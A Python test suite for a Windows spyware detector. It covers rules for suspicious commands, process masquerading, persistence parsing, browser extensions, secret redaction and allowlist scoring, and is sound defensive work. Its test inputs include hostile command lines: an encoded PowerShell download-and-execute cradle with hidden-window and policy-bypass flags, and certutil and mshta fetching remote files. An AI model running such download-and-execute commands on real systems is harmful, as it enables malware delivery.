import base64
import json
import tempfile
import unittest
from pathlib import Path

from spyware_detector import rules
from spyware_detector.allowlist import Allowlist
from spyware_detector.checks import extensions, persistence, system
from spyware_detector.cli import finalise
from spyware_detector.models import LOCATION, Finding
from spyware_detector.report import redact_command, diff_findings


def ids(indicators):
    return {i.rule_id for i in indicators}


class RuleTests(unittest.TestCase):
    def test_encoded_powershell_is_decoded(self):
        blob = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('x')".encode("utf-16-le")).decode()
        found = ids(rules.command_indicators(f"powershell.exe -NoP -w hidden -ep bypass -enc {blob}"))
        self.assertLessEqual({"ps.encoded", "ps.iex", "ps.download", "ps.hidden", "ps.bypass"}, found)

    def test_lolbins(self):
        self.assertIn("lolbin.certutil", ids(rules.command_indicators("certutil -urlcache -f http://x/a a.exe")))
        self.assertIn("lolbin.mshta", ids(rules.command_indicators("mshta.exe http://x/a.hta")))

    def test_benign_commands(self):
        for cmd in (r"C:\Windows\System32\rundll32.exe shell32.dll,Control_RunDLL",
                    "powershell.exe -ExecutionPolicy RemoteSigned -File C:\\a.ps1"):
            self.assertEqual(rules.command_indicators(cmd), [])

    def test_names_are_not_substring_matched(self):
        self.assertEqual(rules.name_indicators("ssh-agent.exe"), [])
        self.assertEqual(rules.name_indicators("spybot.exe"), [])
        self.assertTrue(rules.name_indicators("njrat.exe"))

    def test_ports_need_context(self):
        exe = r"C:\Program Files\App\app.exe"
        self.assertEqual(rules.network_indicators("app.exe", exe, "8.8.8.8", 53), [])
        self.assertEqual(rules.network_indicators("app.exe", exe, "192.168.1.2", 4444), [])
        self.assertIn("net.c2_port", ids(rules.network_indicators("app.exe", exe, "8.8.8.8", 4444)))

    def test_masquerade(self):
        ok = rules.masquerade_indicators("svchost.exe", r"C:\Windows\System32\svchost.exe", "services.exe")
        bad = rules.masquerade_indicators("svchost.exe", r"C:\Temp\svchost.exe", "cmd.exe")
        self.assertEqual(ok, [])
        self.assertEqual(ids(bad), {"masq.path", "masq.parent"})

    def test_paths_with_spaces(self):
        self.assertEqual(rules.extract_executable(r"C:\Program Files\A B\x.exe /run"),
                         r"C:\Program Files\A B\x.exe")
        self.assertEqual(rules.extract_payload(r'rundll32.exe "C:\Users\a b\e.dll",Start'),
                         r"C:\Users\a b\e.dll")


class ParserTests(unittest.TestCase):
    def test_schtasks_quoted_commas_and_repeated_headers(self):
        head = '"HostName","TaskName","Task To Run"'
        text = f'{head}\n"PC","\\A","C:\\a.exe -x 1,2"\n{head}\n'
        rows = persistence.parse_schtasks(text)
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["Task To Run"], "C:\\a.exe -x 1,2")

    def test_wmi(self):
        rows = [{"kind": "consumer", "type": "CommandLineEventConsumer", "name": "c",
                 "command": "cmd.exe /c x"},
                {"kind": "filter", "name": "f", "query": "SELECT 1"},
                {"kind": "binding", "filter": "f", "consumer": "c", "type": "CommandLineEventConsumer"},
                {"kind": "filter", "name": "SCM Event Log Filter", "query": "q"}]
        found = persistence.analyse_wmi(rows)
        self.assertEqual(len(found), 1)
        self.assertIn("persist.wmi_bound", ids(found[0].indicators))

    def test_hosts(self):
        self.assertEqual(system.analyse_hosts("1.2.3.4 reset.example.com"), [])
        self.assertEqual(len(system.analyse_hosts("1.2.3.4 update.microsoft.com")), 1)

    def test_extension_profiles(self):
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp) / "Profile 1" / "Extensions" / "abc" / "1.0"
            folder.mkdir(parents=True)
            (folder / "manifest.json").write_text(json.dumps(
                {"name": "X", "version": "1.0", "permissions": ["cookies"],
                 "host_permissions": ["*://*/*"]}))
            found = extensions.scan_chromium("chrome", Path(tmp))
        self.assertEqual(found[0].details["permissions"], ["<all_urls>", "cookies"])

    def test_locale_independent_schtasks_xml(self):
        xml = """<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
<RegistrationInfo><URI>\\Tarefa</URI></RegistrationInfo>
<Actions><Exec><Command>C:\\Windows\\System32\\calc.exe</Command><Arguments>/q</Arguments></Exec></Actions>
</Task>"""
        rows = persistence.parse_schtasks_xml(xml)
        self.assertEqual(rows[0]["Task To Run"], r"C:\Windows\System32\calc.exe /q")


class UpgradeTests(unittest.TestCase):
    def test_secret_redaction(self):
        command = 'powershell.exe --password "s3cr3t" --token=abc123 Authorization: Bearer xyz'
        redacted = redact_command(command)
        self.assertIn("[REDACTED]", redacted)
        self.assertNotIn("s3cr3t", redacted)
        self.assertNotIn("abc123", redacted)
        self.assertNotIn("Bearer xyz", redacted)

    def test_diff_only_new_or_changed(self):
        old = Finding("process", "unchanged")
        old.add("r1", 30, "why")
        new = Finding("process", "unchanged")
        new.add("r1", 30, "why")
        extra = Finding("process", "new")
        extra.add("r2", 40, "why")
        baseline = {"findings": [old.to_dict()]}
        changed = diff_findings(baseline, [new, extra])
        self.assertEqual([f.title for f in changed], ["new"])

    def test_allowlist_unknown_and_wildcard_validation(self):
        with self.assertRaises(ValueError):
            Allowlist({"unexpected": []})
        allow = Allowlist({"paths": [r"C:\*"]})
        self.assertTrue(any("overly broad" in w for w in allow.validation_warnings()))

    def test_extension_and_signer_allowlist_cannot_hide_behavior(self):
        allow = Allowlist({"extension_ids": ["abc"], "signers": ["Vendor"]})
        finding = Finding("browser_extension", "x", details={"extension_id": "abc"})
        finding.add("ext.unpacked", 55, "unpacked")
        finding.file = {"signature_status": "Valid", "signer": "Vendor"}
        self.assertFalse(allow.suppresses(finding))

    def test_signature_breakdown_never_discounts_behavior(self):
        finding = Finding("process", "x")
        finding.add("ps.iex", 25, "dynamic execution")
        finding.file = {"signature_status": "Valid"}
        finding.compute_score()
        self.assertNotIn(True, [r["signature_discount_applied"] for r in finding.details["_score_breakdown"]
                                if r["kind"] == "behavior"])


class ScoringTests(unittest.TestCase):
    def make(self, signature, kind=LOCATION):
        f = Finding("process", "x", path=r"C:\a\x.exe")
        f.add("r", 30, "why", kind)
        f.file = {"signature_status": signature, "signer": "Vendor"}
        return f

    def test_unsigned_outranks_signed(self):
        reported, _ = finalise([self.make("Valid"), self.make("NotSigned")], Allowlist())
        self.assertEqual([f.file["signature_status"] for f in reported], ["NotSigned"])

    def test_allowlist_never_hides_behaviour(self):
        allow = Allowlist({"signers": ["Vendor"], "paths": [r"C:\a\*"]})
        self.assertTrue(allow.suppresses(self.make("Valid")))
        self.assertFalse(allow.suppresses(self.make("Valid", "behavior")))
        self.assertFalse(allow.suppresses(self.make("HashMismatch")))

    def test_shipped_allowlist_loads(self):
        Allowlist.load(Path(__file__).parent.parent / "allowlist.json")


if __name__ == "__main__":
    unittest.main()
